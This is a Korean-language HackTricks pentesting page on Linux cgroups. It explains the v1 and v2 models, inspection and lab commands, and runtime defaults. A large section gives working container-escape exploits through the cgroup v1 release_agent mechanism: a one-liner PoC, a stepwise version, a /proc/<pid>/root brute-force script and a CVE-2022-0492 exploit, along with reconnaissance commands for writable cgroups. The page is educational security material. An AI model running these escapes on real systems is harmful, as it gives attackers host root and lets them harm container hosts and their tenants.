# cgroups

{{#include ../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>개요

Linux **제어 그룹**은 계정 관리, 제한, 우선순위 지정 및 정책 적용을 위해 프로세스를 그룹화하는 데 사용되는 커널 메커니즘입니다. 네임스페이스가 주로 리소스의 관점을 격리하는 데 쓰인다면, cgroups는 주로 프로세스 집합이 해당 리소스를 **얼마나** 사용할 수 있는지, 경우에 따라서는 어떤 리소스 종류와 **상호작용할 수 있는지**를 제어하는 데 쓰입니다. 사용자가 직접 살펴보지 않더라도 컨테이너는 항상 cgroups에 의존합니다. 거의 모든 최신 런타임에는 커널에 "이 프로세스들은 이 워크로드에 속하고, 이 리소스 규칙이 이들에게 적용된다"고 알리는 방법이 필요하기 때문입니다.

따라서 컨테이너 엔진은 새 컨테이너를 자체 cgroup 하위 트리에 배치합니다. 프로세스 트리가 해당 위치에 놓이면 런타임은 메모리 상한을 설정하고, PID 수를 제한하고, CPU 사용량에 가중치를 부여하고, I/O를 조절하며, 장치 접근을 제한할 수 있습니다. 프로덕션 환경에서는 멀티 테넌트 안전성과 기본적인 운영 위생을 위해 이 기능이 필수적입니다. 의미 있는 리소스 제어가 없는 컨테이너는 메모리를 고갈시키거나, 시스템에 프로세스를 과도하게 생성하거나, CPU와 I/O를 독점할 수 있습니다. 그 결과 호스트나 인접 워크로드가 불안정해질 수 있습니다.

보안 측면에서 cgroups는 두 가지 별개의 이유로 중요합니다. 첫째, 부적절하거나 누락된 리소스 제한은 손쉬운 서비스 거부 공격을 가능하게 합니다. 둘째, 특히 구형 **cgroup v1** 환경의 일부 cgroup 기능은 컨테이너 내부에서 쓰기가 가능할 때 역사적으로 강력한 탈출 수단이 되었습니다.

## <span class="translation-source-anchor" id="v1-vs-v2"></span>v1과 v2 비교

널리 사용되는 cgroup 모델은 크게 두 가지입니다. **cgroup v1**은 여러 컨트롤러 계층을 제공하며, 과거의 익스플로잇 분석 글은 흔히 이 환경에서 사용할 수 있었던 이례적이고 때로는 지나치게 강력한 동작 방식에 초점을 맞춥니다. **cgroup v2**는 더 통합된 계층 구조와 전반적으로 더 깔끔한 동작 방식을 도입합니다. 최신 배포판은 점점 cgroup v2를 선호하지만, 혼합 환경이나 레거시 환경도 여전히 존재하므로 실제 시스템을 검토할 때는 두 모델 모두 여전히 중요합니다.

차이가 중요한 이유는 cgroup v1에서 **`release_agent`** 를 악용한 사례처럼 가장 유명한 컨테이너 탈출 사례 중 일부가 구형 cgroup의 동작 방식과 밀접하게 관련되어 있기 때문입니다. 블로그에서 cgroup 익스플로잇을 접한 독자가 이를 최신 cgroup v2 전용 시스템에 무작정 적용한다면 대상 시스템에서 실제로 가능한 일이 무엇인지 오해할 가능성이 높습니다.

상속된 마이그레이션 디스크립터를 악용해 cgroup v2 네임스페이스에 진입하는 경우는 [cgroup 네임스페이스](namespaces/cgroup-namespace.md#inherited-cgroup-v2-migration-descriptors)를 참조하세요.

## <span class="translation-source-anchor" id="inspection"></span>살펴보기

현재 셸이 어디에 있는지 가장 빠르게 확인하는 방법은 다음과 같습니다.

```bash
cat /proc/self/cgroup
findmnt -T /sys/fs/cgroup
```

`/proc/self/cgroup` 파일에는 현재 프로세스와 연결된 cgroup 경로가 표시됩니다. 최신 cgroup v2 호스트에서는 통합 항목 하나만 표시되는 경우가 많습니다. 구형 호스트나 하이브리드 호스트에서는 여러 v1 컨트롤러 경로가 표시될 수 있습니다. 경로를 확인한 후 `/sys/fs/cgroup` 아래의 해당 파일을 살펴보면 제한과 현재 사용량을 확인할 수 있습니다.

cgroup v2 호스트에서는 다음 명령을 유용하게 사용할 수 있습니다:

```bash
ls -l /sys/fs/cgroup
cat /sys/fs/cgroup/cgroup.controllers
cat /sys/fs/cgroup/cgroup.subtree_control
```

이 파일을 통해 어떤 컨트롤러가 있는지, 그리고 어떤 컨트롤러가 하위 cgroup에 위임되었는지 확인할 수 있습니다. 이러한 위임 모델은 루트리스 및 systemd 관리 환경에서 중요합니다. 런타임이 제어할 수 있는 cgroup 기능이 상위 계층에서 실제로 위임한 범위로 제한될 수 있기 때문입니다.

## <span class="translation-source-anchor" id="lab"></span>실습

메모리 제한 컨테이너를 실행하면 cgroup이 실제로 작동하는 모습을 확인할 수 있습니다:

```bash
docker run --rm -it --memory=256m debian:stable-slim bash
cat /proc/self/cgroup
cat /sys/fs/cgroup/memory.max 2>/dev/null || cat /sys/fs/cgroup/memory.limit_in_bytes 2>/dev/null
```

PID 제한 컨테이너도 실행해 볼 수 있습니다:

```bash
docker run --rm -it --pids-limit=64 debian:stable-slim bash
cat /sys/fs/cgroup/pids.max 2>/dev/null
```

이 예시들은 런타임 플래그와 커널 파일 인터페이스의 관계를 파악하는 데 도움이 됩니다. 런타임이 마법처럼 규칙을 적용하는 것이 아니라, 관련 cgroup 설정을 기록하고 커널이 프로세스 트리에 해당 규칙을 적용하도록 하는 것입니다.

## <span class="translation-source-anchor" id="runtime-usage"></span>런타임 사용

Docker, Podman, containerd, CRI-O는 모두 일반적인 작동 과정에서 cgroup을 사용합니다. 차이는 보통 cgroup을 사용하는지 여부가 아니라 **어떤 기본값을 선택하는지**, **systemd와 어떻게 상호작용하는지**, **루트리스 위임이 어떻게 작동하는지**, 그리고 **설정 중 엔진 수준에서 제어하는 부분과 오케스트레이션 수준에서 제어하는 부분이 얼마나 되는지**에 있습니다.

Kubernetes에서는 리소스 요청과 제한이 결국 노드의 cgroup 설정으로 이어집니다. Pod YAML에서 커널 적용에 이르는 과정은 kubelet, CRI 런타임, OCI 런타임을 거치지만, 규칙을 최종적으로 적용하는 커널 메커니즘은 여전히 cgroup입니다. Incus/LXC 환경에서도 cgroup을 널리 사용합니다. 특히 시스템 컨테이너는 더 복잡한 프로세스 트리를 노출하고 VM에 가까운 운영 방식을 기대하는 경우가 많기 때문입니다.

## <span class="translation-source-anchor" id="misconfigurations-and-breakouts"></span>잘못된 설정과 탈출

cgroup 보안에서 고전적인 문제는 쓰기 가능한 **cgroup v1 `release_agent`** 메커니즘입니다. 이 모델에서 공격자가 적절한 cgroup 파일에 쓸 수 있고 `notify_on_release`를 활성화하며 `release_agent`에 저장된 경로를 제어할 수 있다면, cgroup이 비었을 때 커널이 호스트의 초기 네임스페이스에서 공격자가 선택한 경로를 실행할 수 있습니다. 이 때문에 오래된 분석 자료에서는 cgroup 컨트롤러의 쓰기 가능 여부, 마운트 옵션, 네임스페이스 및 권한(capability) 조건을 중요하게 다룹니다.

`release_agent`를 사용할 수 없는 경우에도 cgroup 설정 오류는 여전히 중요합니다. 지나치게 광범위한 장치 액세스를 허용하면 컨테이너에서 호스트 장치에 접근할 수 있습니다. 메모리 및 PID 제한이 없으면 단순한 코드 실행이 호스트 서비스 거부(DoS)로 이어질 수 있습니다. 루트리스 환경에서 cgroup 위임이 제대로 이루어지지 않으면, 런타임이 실제로 제한을 적용할 수 없었는데도 방어 담당자가 제한이 적용된 것으로 오해할 수 있습니다.

### <span class="translation-source-anchor" id="release_agent-background"></span>`release_agent`의 배경

`release_agent` 기법은 **cgroup v1**에만 적용됩니다. 기본 원리는 cgroup의 마지막 프로세스가 종료될 때 `notify_on_release=1`로 설정되어 있으면, 커널이 `release_agent`에 저장된 경로의 프로그램을 실행한다는 것입니다. 이 실행은 **호스트의 초기 네임스페이스에서** 이루어지므로, 쓰기 가능한 `release_agent`가 컨테이너 탈출 수단이 될 수 있습니다.

이 기법을 사용하려면 공격자에게 일반적으로 다음 권한이 필요합니다:

- 쓰기가 가능한 **cgroup v1** 계층 구조
- 하위 cgroup을 만들거나 사용할 수 있는 권한
- `notify_on_release`를 설정할 수 있는 권한
- `release_agent`에 경로를 쓸 수 있는 권한
- 호스트 관점에서 실행 파일로 확인되는 경로

### <span class="translation-source-anchor" id="classic-poc"></span>기본 PoC

과거에 사용된 한 줄짜리 PoC는 다음과 같습니다:<sup>[[1]](#references)</sup>

```bash
d=$(dirname $(ls -x /s*/fs/c*/*/r* | head -n1))
mkdir -p "$d/w"
echo 1 > "$d/w/notify_on_release"
t=$(sed -n 's/.*\perdir=\([^,]*\).*/\1/p' /etc/mtab)
touch /o
echo "$t/c" > "$d/release_agent"
cat <<'EOF' > /c
#!/bin/sh
ps aux > "$t/o"
EOF
chmod +x /c
sh -c "echo 0 > $d/w/cgroup.procs"
sleep 1
cat /o
```

이 PoC는 페이로드 경로를 `release_agent`에 쓰고, cgroup 해제를 트리거한 다음 호스트에서 생성된 출력 파일을 읽습니다.

### <span class="translation-source-anchor" id="readable-walk-through"></span>단계별 설명

같은 아이디어를 단계별로 나누면 더 쉽게 이해할 수 있습니다.<sup>[[1]](#references)</sup>

1. 쓰기가 가능한 cgroup을 만들고 준비합니다:

```bash
mkdir /tmp/cgrp
mount -t cgroup -o rdma cgroup /tmp/cgrp    # or memory if available in v1
mkdir /tmp/cgrp/x
echo 1 > /tmp/cgrp/x/notify_on_release
```

2. 컨테이너 파일 시스템에 해당하는 호스트 경로를 찾습니다:

```bash
host_path=$(sed -n 's/.*\perdir=\([^,]*\).*/\1/p' /etc/mtab)
echo "$host_path/cmd" > /tmp/cgrp/release_agent
```

3. 호스트 경로에서 접근할 수 있는 페이로드를 둡니다:

```bash
cat <<'EOF' > /cmd
#!/bin/sh
ps aux > /output
EOF
chmod +x /cmd
```

4. cgroup을 비워 실행을 트리거합니다:

```bash
sh -c "echo $$ > /tmp/cgrp/x/cgroup.procs"
sleep 1
cat /output
```

이렇게 하면 호스트에서 호스트 root 권한으로 페이로드가 실행됩니다. 실제 익스플로잇에서는 보통 페이로드가 증명 파일을 쓰거나, 리버스 셸을 생성하거나, 호스트 상태를 변경합니다.

### <span class="translation-source-anchor" id="relative-path-variant-using-procpidroot"></span>`/proc/<pid>/root`를 사용하는 상대 경로 변형

일부 환경에서는 컨테이너 파일 시스템의 호스트 경로가 명확하지 않거나 스토리지 드라이버에 의해 숨겨져 있습니다. 이 경우 페이로드 경로를 `/proc/<pid>/root/...`를 통해 표현할 수 있습니다. 여기서 `<pid>`는 현재 컨테이너의 프로세스에 해당하는 호스트 PID입니다. 이것이 상대 경로 무차별 대입 변형의 기반입니다:<sup>[[2]](#references)</sup>

```bash
#!/bin/sh

OUTPUT_DIR="/"
MAX_PID=65535
CGROUP_NAME="xyx"
CGROUP_MOUNT="/tmp/cgrp"
PAYLOAD_NAME="${CGROUP_NAME}_payload.sh"
PAYLOAD_PATH="${OUTPUT_DIR}/${PAYLOAD_NAME}"
OUTPUT_NAME="${CGROUP_NAME}_payload.out"
OUTPUT_PATH="${OUTPUT_DIR}/${OUTPUT_NAME}"

sleep 10000 &

cat > ${PAYLOAD_PATH} << __EOF__
#!/bin/sh
OUTPATH=\$(dirname \$0)/${OUTPUT_NAME}
ps -eaf > \${OUTPATH} 2>&1
__EOF__

chmod a+x ${PAYLOAD_PATH}

mkdir ${CGROUP_MOUNT}
mount -t cgroup -o memory cgroup ${CGROUP_MOUNT}
mkdir ${CGROUP_MOUNT}/${CGROUP_NAME}
echo 1 > ${CGROUP_MOUNT}/${CGROUP_NAME}/notify_on_release

TPID=1
while [ ! -f ${OUTPUT_PATH} ]
do
  if [ $((${TPID} % 100)) -eq 0 ]
  then
    echo "Checking pid ${TPID}"
    if [ ${TPID} -gt ${MAX_PID} ]
    then
      echo "Exiting at ${MAX_PID}"
      exit 1
    fi
  fi
  echo "/proc/${TPID}/root${PAYLOAD_PATH}" > ${CGROUP_MOUNT}/release_agent
  sh -c "echo \$\$ > ${CGROUP_MOUNT}/${CGROUP_NAME}/cgroup.procs"
  TPID=$((${TPID} + 1))
done

sleep 1
cat ${OUTPUT_PATH}
```

여기서 중요한 요령은 무차별 대입 자체가 아니라 경로 형식입니다. `/proc/<pid>/root/...`를 사용하면 직접적인 호스트 스토리지 경로를 미리 알지 못하더라도 커널이 호스트 네임스페이스에서 컨테이너 파일 시스템 내부의 파일을 확인할 수 있습니다.

### <span class="translation-source-anchor" id="cve-2022-0492-variant"></span>CVE-2022-0492 변형

2022년 CVE-2022-0492는 cgroup v1의 `release_agent`에 쓸 때 **초기** 사용자 네임스페이스에서 `CAP_SYS_ADMIN` 권한을 제대로 확인하지 않았음을 보여 주었습니다. 이로 인해 취약한 커널에서는 이 기법을 훨씬 더 쉽게 사용할 수 있었습니다. cgroup 계층 구조를 마운트할 수 있는 컨테이너 프로세스라면 호스트 사용자 네임스페이스에서 이미 권한을 얻지 않고도 `release_agent`에 쓸 수 있었습니다.<sup>[[3]](#references)</sup>

최소 익스플로잇:

```bash
apk add --no-cache util-linux
unshare -UrCm sh -c '
  mkdir /tmp/c
  mount -t cgroup -o memory none /tmp/c
  echo 1 > /tmp/c/notify_on_release
  echo /proc/self/exe > /tmp/c/release_agent
  (sleep 1; echo 0 > /tmp/c/cgroup.procs) &
  while true; do sleep 1; done
'
```

취약한 커널에서는 호스트가 호스트 루트 권한으로 `/proc/self/exe`를 실행합니다.

실제로 악용할 수 있는지 확인하려면 먼저 환경에서 여전히 쓰기 가능한 cgroup v1 경로나 위험한 장치 접근이 노출되는지 확인합니다:

```bash
mount | grep cgroup
find /sys/fs/cgroup -maxdepth 3 -name release_agent 2>/dev/null -exec ls -l {} \;
find /sys/fs/cgroup -maxdepth 3 -writable 2>/dev/null | head -n 50
ls -l /dev | head -n 50
```

`release_agent`가 있고 쓰기가 가능하다면, 이미 레거시 탈출 취약점이 악용될 수 있는 상황입니다:

```bash
find /sys/fs/cgroup -maxdepth 3 -name notify_on_release 2>/dev/null
find /sys/fs/cgroup -maxdepth 3 -name cgroup.procs 2>/dev/null | head
```

cgroup 경로 자체로 탈출할 수 없다면, 다음으로 실용적인 공격은 흔히 서비스 거부나 정찰입니다:

```bash
cat /sys/fs/cgroup/pids.max 2>/dev/null
cat /sys/fs/cgroup/memory.max 2>/dev/null
cat /sys/fs/cgroup/cpu.max 2>/dev/null
```

이 명령으로 워크로드에 포크 폭탄을 실행하거나, 메모리를 공격적으로 소모하거나, 쓰기 가능한 레거시 cgroup 인터페이스를 악용할 여지가 있는지 빠르게 확인할 수 있습니다.

## <span class="translation-source-anchor" id="checks"></span>점검

대상을 검토할 때 cgroup 점검의 목적은 어떤 cgroup 모델이 사용되는지, 컨테이너에서 쓰기 가능한 컨트롤러 경로가 보이는지, `release_agent` 같은 오래된 탈출 수단이 실제로 관련 있는지를 파악하는 것입니다.

```bash
cat /proc/self/cgroup                                      # Current process cgroup placement
mount | grep cgroup                                        # cgroup v1/v2 mounts and mount options
find /sys/fs/cgroup -maxdepth 3 -name release_agent 2>/dev/null   # Legacy v1 breakout primitive
cat /proc/1/cgroup                                         # Compare with PID 1 / host-side process layout
```

여기서 주목할 점:

- `mount | grep cgroup` 결과에 **cgroup v1**이 표시되면, 오래된 탈출 취약점 관련 글을 더 주의 깊게 살펴볼 만합니다.
- `release_agent`가 존재하고 접근할 수 있다면, 즉시 더 깊이 조사할 가치가 있습니다.
- 표시되는 cgroup 계층 구조에 쓰기가 가능하고 컨테이너에 강력한 권한도 있다면, 환경을 훨씬 더 면밀히 검토해야 합니다.

**cgroup v1**, 쓰기 가능한 컨트롤러 마운트, 그리고 강력한 권한이 있거나 seccomp/AppArmor 보호가 취약한 컨테이너를 발견했다면, 이 조합을 주의 깊게 살펴봐야 합니다. cgroup은 흔히 지루한 리소스 관리 주제로 여겨지지만, 역사적으로 가장 교훈적인 컨테이너 탈출 공격 체인 중 일부에 포함되어 왔습니다. "리소스 제어"와 "호스트에 대한 영향력"의 경계가 사람들이 생각한 것만큼 명확하지 않았기 때문입니다.

## <span class="translation-source-anchor" id="runtime-defaults"></span>런타임 기본값

| 런타임 / 플랫폼 | 기본 상태 | 기본 동작 | 흔히 수동으로 약화하는 방법 |
| --- | --- | --- | --- |
| Docker Engine | 기본적으로 활성화됨 | 컨테이너는 자동으로 cgroup에 배치됩니다. 플래그로 설정하지 않는 한 리소스 제한은 선택 사항입니다. | `--memory`, `--pids-limit`, `--cpus`, `--blkio-weight` 생략; `--device`; `--privileged` |
| Podman | 기본적으로 활성화됨 | `--cgroups=enabled`가 기본값입니다. cgroup 네임스페이스의 기본값은 cgroup 버전에 따라 다릅니다(cgroup v2에서는 `private`, 일부 cgroup v1 설정에서는 `host`). | `--cgroups=disabled`, `--cgroupns=host`, 완화된 장치 접근, `--privileged` |
| Kubernetes | 기본적으로 런타임을 통해 활성화됨 | 노드 런타임은 파드와 컨테이너를 cgroup에 배치합니다. 세밀한 리소스 제어는 `resources.requests` / `resources.limits`에 따라 달라집니다. | 리소스 요청/제한 생략, 권한이 있는 장치 접근, 호스트 수준 런타임의 잘못된 구성 |
| containerd / CRI-O | 기본적으로 활성화됨 | cgroup은 일반적인 수명 주기 관리의 일부입니다. | 장치 제어를 완화하거나 쓰기 가능한 레거시 cgroup v1 인터페이스를 노출하는 직접 런타임 구성 |

중요한 차이는 **cgroup의 존재**는 대개 기본값인 반면, **유용한 리소스 제한**은 명시적으로 구성하지 않는 한 선택 사항인 경우가 많다는 점입니다.



## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [Docker 컨테이너 탈출 이해하기](https://blog.trailofbits.com/2019/07/19/understanding-docker-container-escapes/)
- [2] [권한 있는 컨테이너 탈출 - Control Groups release_agent](https://blog.ajxchapman.com/posts/2020/11/19/privileged-container-escape.html)
- [3] [Cgroups에 영향을 미치는 새로운 Linux 취약점 CVE-2022-0492: 컨테이너가 탈출할 수 있을까요?](https://unit42.paloaltonetworks.com/cve-2022-0492-cgroups/)
{{#include ../../../../banners/hacktricks-training.md}}
